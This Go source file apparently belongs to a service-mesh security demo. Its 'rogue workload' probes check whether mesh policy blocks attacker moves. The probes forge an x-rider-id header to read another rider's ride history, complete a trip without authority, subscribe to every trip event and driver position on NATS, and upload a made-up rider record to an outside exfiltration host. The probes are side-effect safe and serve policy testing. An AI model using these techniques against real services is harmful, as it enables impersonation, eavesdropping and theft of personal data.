// Package probes holds the rogue workload's attacks (spec 7.2): each tries
// one thing an attacker inside the mesh would, and reports whether the mesh
// allowed it. Every probe is side-effect safe: the NATS probe never
// publishes, and the trip probe completes only the trip ops-api picked.
package probes

import (
	"bytes"
	"context"
	"errors"
	"fmt"
	"io"
	"net"
	"net/http"
	"net/url"
	"strings"
	"sync"
	"sync/atomic"
	"syscall"
	"time"

	"github.com/nats-io/nats.go"

	"github.com/day0ops/hail/pkg/api"
)

// Probe names, as listed by rogue-probe steps.
const (
	HistoryForge = "history-forge"
	TripComplete = "trip-complete"
	NatsDump     = "nats-dump"
	Exfil        = "exfil"
)

// Errors returned by Prober.Run for a request it cannot run.
var (
	ErrUnknownProbe = errors.New("probes: unknown probe")
	ErrMissingInput = errors.New("probes: missing input")
)

// DetailReset is the detail of a probe a connection reset denied: ztunnel
// resets a connection an L4 policy denies.
const DetailReset = "connection reset (L4)"

// maxDetail bounds the response body text kept in a result's detail.
const maxDetail = 200

// The NATS probe reads every trip event and every driver's live position,
// as the driver_positions KV bucket publishes it.
const (
	natsTrips     = "trips.>"
	natsPositions = "$KV.driver_positions.>"
)

// natsConnectTimeout bounds the NATS dial and handshake.
const natsConnectTimeout = 3 * time.Second

// sampleRecord is the rider record the exfil probe uploads. It is made up.
const sampleRecord = `{"riderId":"00000000-0000-0000-0001-000000000001","name":"Demo Rider",` +
	`"email":"demo-rider-1@hail.example","phone":"+1-555-0101","home":{"lat":37.7793,"lng":-122.4193}}`

// Request is the body of POST /probes/{name}.
type Request struct {
	// TargetRiderID is the rider history-forge impersonates.
	TargetRiderID string `json:"targetRiderId,omitempty"`
	// TripID is the trip trip-complete completes.
	TripID string `json:"tripId,omitempty"`
}

// Prober runs probes against the services it names.
type Prober struct {
	// HTTP makes the HTTP probes' calls.
	HTTP *http.Client
	// HistoryURL and TripURL are history-service and trip-service, as
	// http://<service>.<app namespace>.
	HistoryURL, TripURL string
	// ExfilURL is the outside host the exfil probe uploads to.
	ExfilURL string
	// NatsURL is the NATS server the nats-dump probe reads.
	NatsURL string
	// NatsWindow is the longest nats-dump reads.
	NatsWindow time.Duration
	// NatsWant is how many trip events nats-dump reads before it stops
	// early. Across the fleet they arrive only every few seconds, so a short
	// fixed window often read none.
	NatsWant int
}

// Run runs probe name with req. It returns ErrUnknownProbe for a name it
// does not know and ErrMissingInput when req lacks what the probe needs;
// every other failure is a result with outcome error.
func (p *Prober) Run(ctx context.Context, name string, req Request) (api.ProbeResult, error) {
	var res api.ProbeResult
	switch name {
	case HistoryForge:
		if req.TargetRiderID == "" {
			return api.ProbeResult{}, fmt.Errorf("%w: %s needs targetRiderId", ErrMissingInput, name)
		}
		h := http.Header{}
		h.Set("x-rider-id", req.TargetRiderID)
		res = p.httpProbe(ctx, http.MethodGet, p.HistoryURL+"/rides?limit=5", h, nil)
	case TripComplete:
		if req.TripID == "" {
			return api.ProbeResult{}, fmt.Errorf("%w: %s needs tripId", ErrMissingInput, name)
		}
		u := p.TripURL + "/rides/" + url.PathEscape(req.TripID) + "/complete"
		body := []byte(`{"distanceMeters":1000,"durationSeconds":60}`)
		res = p.httpProbe(ctx, http.MethodPost, u, nil, body)
	case NatsDump:
		res = p.natsProbe(ctx)
	case Exfil:
		res = p.httpProbe(ctx, http.MethodPost, p.ExfilURL+"/upload", nil, []byte(sampleRecord))
	default:
		return api.ProbeResult{}, fmt.Errorf("%w: %q", ErrUnknownProbe, name)
	}
	res.Probe = name
	res.At = time.Now().UTC()
	return res, nil
}

// httpProbe makes one call on a fresh connection, so an L4 policy applied
// since the last probe is evaluated rather than bypassed by a pooled one.
func (p *Prober) httpProbe(ctx context.Context, method, u string, h http.Header, body []byte) api.ProbeResult {
	req, err := http.NewRequestWithContext(ctx, method, u, bytes.NewReader(body))
	if err != nil {
		return errorResult(err)
	}
	req.Close = true
	if h != nil {
		req.Header = h
	}
	if body != nil {
		req.Header.Set("Content-Type", "application/json")
	}
	resp, err := p.HTTP.Do(req)
	if err != nil {
		return connError(err)
	}
	defer resp.Body.Close()
	text, _ := io.ReadAll(io.LimitReader(resp.Body, maxDetail))
	detail := strings.TrimSpace(fmt.Sprintf("%d %s", resp.StatusCode, bytes.TrimSpace(text)))
	switch {
	// The probed paths return no app-level 403, so a 403 is the waypoint's.
	case resp.StatusCode == http.StatusForbidden:
		return api.ProbeResult{Outcome: api.ProbeDenied, Detail: detail}
	case resp.StatusCode >= 200 && resp.StatusCode < 300:
		return api.ProbeResult{Outcome: api.ProbeAllowed, Detail: fmt.Sprintf("%d %s", resp.StatusCode, http.StatusText(resp.StatusCode))}
	default:
		return api.ProbeResult{Outcome: api.ProbeError, Detail: detail}
	}
}

// natsProbe connects as a plain core NATS client, subscribes to trip events
// and driver positions and counts what it reads until it has NatsWant trip
// events or NatsWindow passes. It never publishes: no JetStream API either,
// since every JetStream call is a publish to $JS.API.
func (p *Prober) natsProbe(ctx context.Context) api.ProbeResult {
	nc, err := nats.Connect(p.NatsURL,
		nats.Name("rogue"),
		nats.Timeout(natsConnectTimeout),
		nats.NoReconnect(),
	)
	if err != nil {
		return connError(err)
	}
	defer nc.Close()
	var trips, positions atomic.Int64
	enough := make(chan struct{})
	var once sync.Once
	tripSub, err := nc.Subscribe(natsTrips, func(*nats.Msg) {
		if trips.Add(1) >= int64(p.NatsWant) {
			once.Do(func() { close(enough) })
		}
	})
	if err != nil {
		return connError(err)
	}
	posSub, err := nc.Subscribe(natsPositions, func(*nats.Msg) { positions.Add(1) })
	if err != nil {
		return connError(err)
	}
	if err := nc.FlushTimeout(natsConnectTimeout); err != nil {
		return connError(err)
	}
	start := time.Now()
	read := p.NatsWindow
	t := time.NewTimer(p.NatsWindow)
	defer t.Stop()
	select {
	case <-ctx.Done():
		return errorResult(ctx.Err())
	case <-enough:
		read = time.Since(start).Round(100 * time.Millisecond)
	case <-t.C:
	}
	if !nc.IsConnected() {
		if err := nc.LastError(); err != nil {
			return connError(err)
		}
		return api.ProbeResult{Outcome: api.ProbeDenied, Detail: DetailReset}
	}
	for _, sub := range []*nats.Subscription{tripSub, posSub} {
		if err := sub.Unsubscribe(); err != nil {
			return errorResult(err)
		}
	}
	return api.ProbeResult{
		Outcome: api.ProbeAllowed,
		Detail:  fmt.Sprintf("read %d trip events and %d driver positions in %s", trips.Load(), positions.Load(), read),
	}
}

// connError classifies a connection failure: a reset or a connection closed
// before any response is an L4 denial, anything else (timeout, DNS) an
// error. The probe never closes its own connection early, so a write to a
// broken or closed one is the same denial, met before the read sees it.
func connError(err error) api.ProbeResult {
	if errors.Is(err, syscall.ECONNRESET) || errors.Is(err, syscall.EPIPE) || errors.Is(err, net.ErrClosed) ||
		errors.Is(err, io.EOF) || errors.Is(err, io.ErrUnexpectedEOF) ||
		strings.Contains(err.Error(), "connection reset") {
		return api.ProbeResult{Outcome: api.ProbeDenied, Detail: DetailReset}
	}
	return errorResult(err)
}

func errorResult(err error) api.ProbeResult {
	return api.ProbeResult{Outcome: api.ProbeError, Detail: err.Error()}
}
